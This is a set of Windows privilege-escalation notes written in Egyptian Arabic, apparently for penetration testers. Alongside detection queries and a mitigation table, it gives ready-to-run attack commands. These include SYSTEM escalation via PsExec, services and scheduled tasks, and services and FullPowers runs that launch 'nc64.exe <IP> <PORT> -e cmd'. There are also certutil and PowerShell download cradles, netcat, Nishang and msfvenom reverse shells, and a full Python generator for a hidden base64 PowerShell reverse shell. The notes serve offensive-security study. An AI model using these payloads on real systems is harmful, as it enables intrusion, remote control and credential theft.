📌 ويندوز عنده **Object Manager** (namespace داخلي زي `\??\` و `\Device\` و `\RPC Control\`). أي يوزر يقدر يعمل **symbolic links** في أماكن معيّنة من الـ namespace ده. لما تدمجها مع **junction** على فولدر، بتخلي مسار شكله عادي (`C:\Users\me\folder\file`) يتحوّل فعليًا لمسار تاني (`C:\Windows\System32\...`). فالـ process المميز (Defender) **فاكر إنه بيتعامل مع ملفك** وهو فعليًا بيتعامل مع ملف في System32. (ده نفس الأساس اللي في قسم Arbitrary File Delete / Move فوق.)
🔧 أدوات James Forshaw (`CreateSymlink` و `CreateMountPoint` في **symboliclink-testing-tools**) هي المرجع لفهم الفكرة دي.

### 3) Cloud Filter API (cfapi) – Cloud Hydration

📌 **Cloud Filter API** هو اللي بيخلي OneDrive "Files On-Demand" يشتغل: الملف بيظهر على الديسك كـ **placeholder** (فاضي)، ولما حد يفتحه، الـ **sync provider** بيستقبل **callback** ويجيب المحتوى ("hydration"). أي يوزر يقدر يسجّل نفسه **sync root provider** على فولدر بتاعه.
🎯 ShieldBreak بيسجّل callback خاص بيه، فلما Defender يعمل scan للملف ويطلب المحتوى، **اليوزر هو اللي بيقرر المحتوى ده إيه وإمتى يتغيّر** — يعني بيدّي Defender محتوى في الأول ويبدّله بعدين.

### 4) CLFS (Common Log File System)

📌 **CLFS** نظام logging جوه kernel ويندوز (ملفات `.blf`)، واتعرف تاريخيًا بثغرات privesc كتير. هنا بيُستخدم كجزء من حركة **تبديل الملفات** أثناء الـ scan عشان الملف اللي Defender في الآخر يكتبه يبقى الـ DLL الخبيثة.

### 5) Phantom DLL Hijacking عن طريق Scheduled Task

📌 `wer.dll` (مكتبة Windows Error Reporting) فيها كود **بيحاول يحمّل `phoneinfo.dll`** من System32 — والملف ده **مش موجود افتراضيًا** في ويندوز (**Phantom DLL**). الـ scheduled task **QueueReporting** بيشغّل `wermgr.exe -upload` بـ "Run with highest privileges". فأول ما `phoneinfo.dll` يبقى موجود، أي تشغيل للـ task ده بيحمّله **كـ SYSTEM**.
🎯 ده مثال ممتاز لقسم **DLL Hijacking (Phantom DLL)**: الصعب مش التحميل، الصعب إنك **تكتب في System32** — وده بالظبط اللي ShieldBreak بيحلّه باستغلال Defender. (نفس الـ phantom DLL ده ممكن يُستخدم بعد أي primitive يديك كتابة في System32، زي SeManageVolume أو SeRestore.)

## العيلة: ثغرات Defender و Windows التانية من نفس الباحث (2026)

| الاسم | CVE | الفكرة |
|---|---|---|
| **BlueHammer / RedSun / UnDefend** | — | سلسلة ثغرات Defender في أبريل 2026، و BlueHammer اتشاف بيتستغل فعليًا بعد أسابيع من نشره |
| **RoguePlanet** | CVE-2026-50656 | **Race condition (TOCTOU)** في عملية الـ quarantine بتاعة `mpengine.dll`: بيستخدم virtual disks وعمليات NT native على الملفات عشان يخلي Defender يكتب فوق ملفات النظام. اتعمل له patch في يوليو 2026 (engine `1.1.26060.3008`) |
| **ShieldBreak** | CVE-2026-69414 | الموضح فوق — طريق مختلف تمامًا (cfapi + CLFS) لنفس النتيجة، فـ patch الـ RoguePlanet محماش منه |
| **LegacyHive** | CVE-2026-62832 | **Link following** في User Profile Service: يوزر معاه credentials حساب محلي تاني يقدر يخلي الخدمة تحمّل registry hive يوزر تاني ← وصول لبياناته وصلاحيات admin. اتعمل له patch في أغسطس 2026 |

📌 **الدرس:** أي component شغال كـ SYSTEM وبيعمل عمليات على ملفات اليوزر يقدر يتحكم فيها (antivirus، backup agents، updaters) هو **سطح هجوم**. الـ patch بيقفل الطريقة دي بس، مش الفكرة كلها.

## Enumeration والكشف (من ناحية الدفاع والـ lab)

```powershell
# نسخة Defender (engine / platform)
Get-MpComputerStatus | select AMEngineVersion,AMProductVersion,AntivirusEnabled,RealTimeProtectionEnabled,IsTamperProtected

# phoneinfo.dll مش المفروض يكون موجود افتراضيًا
Test-Path C:\Windows\System32\phoneinfo.dll
Get-Item C:\Windows\System32\phoneinfo.dll -ErrorAction SilentlyContinue | select FullName,CreationTime,LastWriteTime

# الـ scheduled task اللي بيحمّله
Get-ScheduledTask -TaskName QueueReporting | select TaskPath,State
(Get-ScheduledTask -TaskName QueueReporting).Actions
Get-ScheduledTask -TaskName QueueReporting | Get-ScheduledTaskInfo      # آخر تشغيل

# Sync roots (Cloud Filter) متسجلة – واحد مش OneDrive ومش معروف = مريب
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\SyncRootManager" -ErrorAction SilentlyContinue | select PSChildName
```

📌 **الشرح:**
- **نسخة الـ engine:** قارنها بالنسخة اللي فيها الـ fix في صفحة MSRC.
- **`phoneinfo.dll` موجود في System32** = مؤشر قوي جدًا على الاستغلال (أو على استغلال أي phantom DLL hijack بنفس الطريقة).
- **QueueReporting** اتشغّل في وقت غريب أو `wermgr.exe` عمل process ابن (`conhost.exe` / `cmd.exe`) كـ SYSTEM = مريب.
- **Sync root provider** متسجّل باسم مش معروف (مش OneDrive / Dropbox / Google Drive) = مريب.

## الحماية (لحد ما الـ patch يتطبق)

- طبّق آخر **Defender platform / engine updates** (Defender بيتحدّث لوحده غالبًا، اتأكد إن الجهاز بياخدها).
- خلي **Tamper Protection** شغال.
- **ASR rules** في وضع **Block** مش Audit.
- **Application Control** (WDAC / AppLocker) يمنع تحميل DLLs غير موقّعة في System32.
- EDR rules على: `wermgr.exe` أو `conhost.exe` بيعملوا processes غير متوقعة، تحميل DLL جديدة من System32 خارج وقت الـ updates، تعديل `phoneinfo.dll`، تشغيل غير طبيعي لـ QueueReporting.
- قلّل عدد الحسابات اللي ليها local admin، واعمل hunting في الـ telemetry من يوم 12 أغسطس 2026.

---

# 👑 From Admin / High to SYSTEM

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20PsExec-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
[![GitHub](https://img.shields.io/badge/GitHub-decoder--it%2Fpsgetsystem-181717?logo=github)](https://github.com/decoder-it/psgetsystem)

![من Admin لـ SYSTEM](images/diag-lpe-admin-system.png)
*من local admin (high integrity) لـ SYSTEM: **PsExec -s** (service ← 7045)، **scheduled task / service** كـ SYSTEM (4698 / 7045)، **token theft** بـ SeDebug، أو **PPID spoofing**. كلها شغالة، والفرق في الأثر اللي بتسيبه.*

```powershell
# 1) PsExec
.\PsExec64.exe -accepteula -s -i cmd.exe

# 2) Service جديدة
sc.exe create evilsvc binPath= "cmd /c C:\Users\Public\nc64.exe <IP> <PORT> -e cmd.exe" start= demand
sc.exe start evilsvc
sc.exe delete evilsvc

# 3) Scheduled Task كـ SYSTEM
schtasks /create /tn evil /tr "C:\Users\Public\evil.exe" /sc once /st 00:00 /ru SYSTEM
schtasks /run /tn evil
schtasks /delete /tn evil /f

# 4) SeDebug ← ورث token بتاع process شغال كـ SYSTEM
. .\psgetsys.ps1
ImpersonateFromParentPid -ppid (Get-Process winlogon)[0].Id -command "C:\Windows\System32\cmd.exe" -cmdargs ""
```

📌 **الشرح:** لما تكون **أدمن High Integrity** (بعد UAC)، الوصول لـ SYSTEM سهل لأن الأدمن يقدر يعمل services و tasks:
- **PsExec `-s`:** بيعمل service مؤقتة وبيشغّل الأمر كـ SYSTEM (`-i` تفاعلي على الـ desktop).
- **Service / Task جديدة:** نفس الفكرة يدوي — الـ services والـ tasks بـ `/ru SYSTEM` بتشتغل كـ SYSTEM.
- **psgetsystem:** بيستخدم SeDebugPrivilege (اللي الأدمن عنده) عشان يعمل process جديد **ابنه الـ parent بتاعه process شغال كـ SYSTEM** (زي `winlogon`)، فيورث الـ token بتاعه.

## From LOCAL SERVICE / NETWORK SERVICE to Full Privileges

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FFullPowers-181717?logo=github)](https://github.com/itm4n/FullPowers)

```powershell
whoami /priv              # privileges قليلة (من غير SeImpersonate مثلًا)
.\FullPowers.exe -c "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd" -z
```

📌 **الشرح:** لو بقيت `LOCAL SERVICE` أو `NETWORK SERVICE` بس الـ service اتعملت بـ privileges محدودة (من غير SeImpersonate)، **FullPowers** بيعمل scheduled task بنفس الحساب وبيطلب فيه **الـ privileges الافتراضية** للحساب ده بالاسم (ومنها **SeImpersonate** و **SeAssignPrimaryToken**). بعدها تستخدم Potato ← SYSTEM. الخطوات كاملة في سيناريو الـ Restricted Token في القسم 6.

> 🧪 **مثال تطبيقي:** بعد UAC bypass عندنا cmd **High** كـ local admin، بس `lsadump::secrets` محتاج SYSTEM ← `PsExec64.exe -accepteula -s -i cmd.exe` ← `whoami` = `nt authority\system` ← `lsadump::secrets` و `lsadump::sam`. أهدى بديل: scheduled task واحد مؤقت كـ SYSTEM وامسحه بعدها.

---

# 1️⃣7️⃣ File Transfer

```powershell
certutil -urlcache -split -f http://<IP>/file.exe C:\Users\Public\file.exe
iwr -Uri http://<IP>/file.exe -OutFile C:\Users\Public\file.exe
(New-Object Net.WebClient).DownloadFile('http://<IP>/file.exe','C:\Users\Public\file.exe')
copy \\<IP>\share\file.exe C:\Users\Public\
```

```bash
# على جهازك
python3 -m http.server 80
impacket-smbserver share . -smb2support
```

📌 **الشرح:**
- `certutil`: أداة شهادات بس بتقدر تنزّل ملفات — موجودة في كل ويندوز بس **Defender بيكشفها** كـ LOLBin.
- `iwr` / `WebClient`: الطريقة العادية في PowerShell.
- **SMB**: بتعمل share على جهازك بـ impacket وتنسخ منه مباشرة (أو تشغّل من غير ما تنسخ: `\\<IP>\share\file.exe`).
- `C:\Users\Public` فولدر أي يوزر يقدر يكتب فيه.

---

# 1️⃣8️⃣ Reverse Shells

## Netcat

[![GitHub](https://img.shields.io/badge/GitHub-int0x33%2Fnc.exe-181717?logo=github)](https://github.com/int0x33/nc.exe)

```bash
nc -lvnp <PORT>                                    # على جهازك
```

```powershell
iwr -Uri http://<IP>/nc64.exe -OutFile C:\Users\Public\nc64.exe
C:\Users\Public\nc64.exe <IP> <PORT> -e cmd        # على الضحية
```

📌 **الشرح:** `-e cmd` بيوصّل الـ input / output بتاع `cmd.exe` بالاتصال، فتتحكم في الجهاز من الـ listener.

## Invoke-PowerShellTcp (Nishang)

[![GitHub](https://img.shields.io/badge/GitHub-samratashok%2Fnishang-181717?logo=github)](https://github.com/samratashok/nishang)

```powershell
. .\Invoke-PowerShellTcp.ps1
Invoke-PowerShellTcp -Reverse -IPAddress <IP> -Port <PORT>
```

📌 **الشرح:** reverse shell بـ PowerShell خالص من غير ملفات exe.

## msfvenom

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f exe -o shell.exe
```

📌 **الشرح:** بيعمل exe فيه reverse shell. `windows/x64/shell_reverse_tcp` = **stageless** (بيشتغل مع `nc`). لو استخدمت `shell/reverse_tcp` (staged) لازم `multi/handler` في Metasploit.

## PowerShell Base64 One-liner (Python generator)

```python
#!/usr/bin/env python3
import sys
import base64

IP = "192.168.122.1"
PORT = 7777

def gen_payload(ip, port):
    payload = f"$client = New-Object System.Net.Sockets.TCPClient(\"{ip}\", {port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"
    return "powershell -nop -w hidden -e " + base64.b64encode(payload.encode('utf-16-le')).decode()

def main():
    ip, port = (sys.argv[1], sys.argv[2]) if len(sys.argv) >= 3 else (IP, PORT)
    print(f"[INFO]: Generating payload for {ip=} {port=}\n")
    print(gen_payload(ip, port))

if __name__ == "__main__":
    main()
```

```bash
python3 base64_powershell.py <IP> <PORT>
```

📌 **الشرح:** السكريبت بيولّد reverse shell بـ PowerShell (TCPClient بيقرا الأوامر من الاتصال، ينفذها بـ `iex`، ويرجّع النتيجة)، وبيعمله **Base64 بـ UTF-16LE** لأن `powershell -e` (EncodedCommand) بيطلب الـ encoding ده بالظبط. `-nop` من غير profile، `-w hidden` من غير نافذة. (اتبسّط `encode('utf16')[2:]` لـ `encode('utf-16-le')` — نفس النتيجة من غير شيل الـ BOM يدوي.)

---

# 1️⃣9️⃣ Cross Compilation

```bash
sudo apt install mingw-w64              # Debian / Kali / Ubuntu
sudo pacman -S mingw-w64-gcc            # Arch

x86_64-w64-mingw32-gcc hello.c -static -o hello.exe                                   # exe 64-bit
i686-w64-mingw32-gcc hello.c -static -o hello32.exe                                   # exe 32-bit
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c                                     # DLL
x86_64-w64-mingw32-gcc -mwindows -municode -O2 -s -o simpleService.exe simpleService.c   # Windows service
```

📌 **الشرح:** بتعمل compile لـ exe / DLL ويندوز من جهاز Linux. `-static` بيدمج المكتبات جوه الملف عشان ميحتاجش DLLs على الضحية. `-mwindows` من غير console window، `-municode` بيستخدم `wmain` (Unicode)، `-s` بيشيل الـ symbols.

---

# 2️⃣0️⃣ Enumeration Scripts

## winPEAS

[![GitHub](https://img.shields.io/badge/GitHub-peass--ng%2FPEASS--ng-181717?logo=github)](https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS)

```powershell
.\winPEASx64.exe                      # كل الفحوصات
.\winPEASx64.exe quiet servicesinfo   # الـ services بس
.\winPEASx64.exe log                  # يحفظ في out.txt
. .\winPEAS.ps1                       # نسخة PowerShell (winPEAS/winPEASps1/winPEAS.ps1)
```

📌 **الشرح:** أشمل أداة: بتفحص كل التكنيكات اللي في النوتة دي وبتلوّن النتايج (🔴 أحمر/أصفر = احتمال كبير). نسخة `.ps1` مفيدة لو الـ exe اتمسك.

## PrivescCheck

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FPrivescCheck-181717?logo=github)](https://github.com/itm4n/PrivescCheck)

```powershell
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report PrivescCheck_$($env:COMPUTERNAME) -Format TXT,HTML"
```

📌 **الشرح:** سكريبت PowerShell نضيف ودقيق (نتايج false positive أقل من winPEAS). `-Extended` فحوصات إضافية، `-Report` يحفظ تقرير. `-ep bypass` بيتخطى الـ Execution Policy (مش حماية أمنية، مجرد إعداد).

## PowerUp

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc)

```powershell
. .\PowerUp.ps1
Invoke-AllChecks                     # أو Invoke-PrivescAudit -HTMLReport
Get-ModifiableService                # services تقدر تعدّلها
Get-UnquotedService                  # unquoted paths
Get-ModifiableServiceFile            # binaries قابلة للكتابة
Invoke-ServiceAbuse -Name <SERVICE> -UserName <USER>   # استغلال: يضيف اليوزر لـ Administrators
```

📌 **الشرح:** فحص + **استغلال** في نفس الأداة. قديمة ومعروفة لـ Defender.

## SharpUp / Seatbelt

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSharpUp-181717?logo=github)](https://github.com/GhostPack/SharpUp)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSeatbelt-181717?logo=github)](https://github.com/GhostPack/Seatbelt)

```powershell
.\SharpUp.exe audit
.\Seatbelt.exe -group=all
.\Seatbelt.exe -group=user
```

📌 **الشرح:** **SharpUp** = PowerUp مكتوب بـ C#. **Seatbelt** أداة situational awareness: بتجمع معلومات كتير عن الجهاز (credentials، إعدادات أمنية، history، tokens) من غير استغلال.

## BeRoot

[![GitHub](https://img.shields.io/badge/GitHub-AlessandroZ%2FBeRoot-181717?logo=github)](https://github.com/AlessandroZ/BeRoot)

```powershell
.\beRoot.exe
```

📌 **الشرح:** بتفحص الـ misconfigurations الشائعة (services، AlwaysInstallElevated، tasks، فولدرات قابلة للكتابة في الـ PATH).

## Privesc (enjoiz)

[![GitHub](https://img.shields.io/badge/GitHub-enjoiz%2FPrivesc-181717?logo=github)](https://github.com/enjoiz/Privesc)

```powershell
. .\privesc.ps1
```

📌 **الشرح:** سكريبت PowerShell بسيط بيدوّر على الـ misconfigurations اللي بتوصل لـ privesc.

## PrivKit (Cobalt Strike BOF)

[![GitHub](https://img.shields.io/badge/GitHub-merterpreter%2FPrivKit-181717?logo=github)](https://github.com/merterpreter/PrivKit)

```text
beacon> privcheck
```

📌 **الشرح:** **Beacon Object File** بيشتغل جوه الـ beacon نفسه (من غير process جديد ولا PowerShell) وبيفحص: unquoted paths، AlwaysInstallElevated، autologon، credential manager، الـ privileges، services و tasks قابلة للتعديل.

---

# 🛡️ Mitigation (الحماية من كل تكنيك)

| التكنيك | الحماية |
|---|---|
| **SeImpersonate / Potatoes** | متدّيش حسابات الخدمات privileges مش محتاجاها، استخدم **gMSA** و virtual accounts، اقفل Print Spooler لو مش مستخدم |
| **SeBackup / SeRestore** | جروب Backup Operators فاضي غير للحسابات المخصصة، راقب `reg save` على SAM / SYSTEM |
| **Weak Service Permissions** | راجع الـ SDDL بتاع كل service — مفيش `DC` / `WD` / `WO` لـ Users / Authenticated Users |
| **Weak Service Binary / Folder** | الـ binaries في `Program Files` بـ ACL افتراضي (Users = RX بس) |
| **Unquoted Service Path** | حط المسار بين quotes في `ImagePath`، ومتسمحش بكتابة في `C:\` و `Program Files` |
| **Weak Registry Permissions** | `HKLM\SYSTEM\CurrentControlSet\Services\*` للـ SYSTEM و Administrators بس |
| **DLL Hijacking** | متحطش فولدرات قابلة للكتابة في الـ System PATH، البرامج تحمّل DLLs بمسار كامل، فعّل `SafeDllSearchMode` |
| **AlwaysInstallElevated** | القيمتين = `0` (أو امسحهم) في HKLM و HKCU |
| **Run Keys / Startup Folder** | الـ ACL على الـ keys والفولدرات والـ exe اللي فيها للأدمنز بس |
| **Scheduled Tasks** | السكريبتات اللي بتشغّلها tasks كـ SYSTEM في فولدرات محمية |
| **UAC Bypass** | `ConsentPromptBehaviorAdmin = 2` (Always Notify)، والأدمنز يستخدموا حساب عادي للشغل اليومي |
| **Stored Credentials (cmdkey / runas)** | متحفظش credentials أدمن على أجهزة مشتركة |
| **Unattend / GPP / Configs** | امسح ملفات التسطيب بعد الـ deployment، متستخدمش GPP passwords، استخدم **LAPS** |
| **PowerShell History / Hardcoded / Git** | متكتبش باسوردات في أوامر أو كود، استخدم secret manager، اعمل scan للـ repos بأدوات زي gitleaks |
| **Credentials في LSASS** | WDigest = 0، فعّل **RunAsPPL** و **Credential Guard** |
| **WSUS over HTTP** | WSUS بـ **HTTPS** بس |
| **KrbRelayUp** | فعّل **LDAP Signing** و **Channel Binding**، و `ms-DS-MachineAccountQuota = 0` |
| **Missing Patches** | Patch management منتظم |
| **ShieldBreak / Defender engine abuse** | آخر Defender engine updates، Tamper Protection، ASR في Block، WDAC، مراقبة `phoneinfo.dll` و QueueReporting |

---

# 2️⃣1️⃣ AMSI (للمعرفة)

📌 **الفكرة:** **AMSI** (Antimalware Scan Interface) واجهة بتخلي PowerShell و .NET و VBScript و JScript يبعتوا أي كود **قبل تنفيذه** للـ antivirus يفحصه — حتى لو الكود متحمّل في الذاكرة أو متعمل له obfuscation. ده السبب إن PowerUp و PowerView بيتمسكوا حتى لو حمّلتهم بـ `iex`.

📌 **إزاي بيشتغل:** PowerShell بينادي `AmsiScanBuffer()` من `amsi.dll` قبل ما ينفّذ أي script block، والـ AV بيرد بـ clean أو malicious.

📌 **الـ bypasses بتشتغل على فكرة واحدة:** إنك تخلي الـ process يفتكر إن AMSI مش شغال، أو تبوّظ نتيجة الفحص جوه الـ process نفسه — بس معظم الـ bypasses العامة المعروفة **Defender بيكشفها بالـ signature** دلوقتي، والفحص نفسه ممكن يتسجل.

> ℹ️ الكود اتشال من النوتة دي.

---

# 📚 المراجع

- [Potatoes – Windows Privilege Escalation (Jorge Lajara)](https://jlajara.gitlab.io/Potatoes_Windows_Privesc) — مصدر رسومات الـ Potatoes
- [PrintSpoofer – Abusing Impersonation Privileges (itm4n)](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [Dynamic-link library search order (Microsoft Docs)](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [GPOddity – Exploiting AD GPOs through NTLM relaying (Synacktiv)](https://www.synacktiv.com/en/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [HackTricks – Windows Local Privilege Escalation](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation)
- [ShieldBreak: A Full Bypass of Microsoft's Defender Patch (Cloud Security Alliance)](https://labs.cloudsecurityalliance.org/research/csa-research-note-shieldbreak-defender-patch-bypass-20260813/)
- [ShieldBreak Zero-Day PoC Claims Microsoft Defender Patch Bypass (The Hacker News)](https://thehackernews.com/2026/08/shieldbreak-zero-day-poc-claims.html)
- [Hunting Windows Defender remediation abuse and cloud files hijacking (LevelBlue SpiderLabs)](https://www.levelblue.com/blogs/spiderlabs-blog/cloud-sync-root-registrationshieldbreak-hunting-windows-defender-remediation-abuse-and-cloud-files-hijacking)
- [Windows Local Privilege Escalation Cookbook (nickvourd)](https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook) — مصدر صور الـ enumeration والاستغلال، وفيه lab setup لكل تكنيك

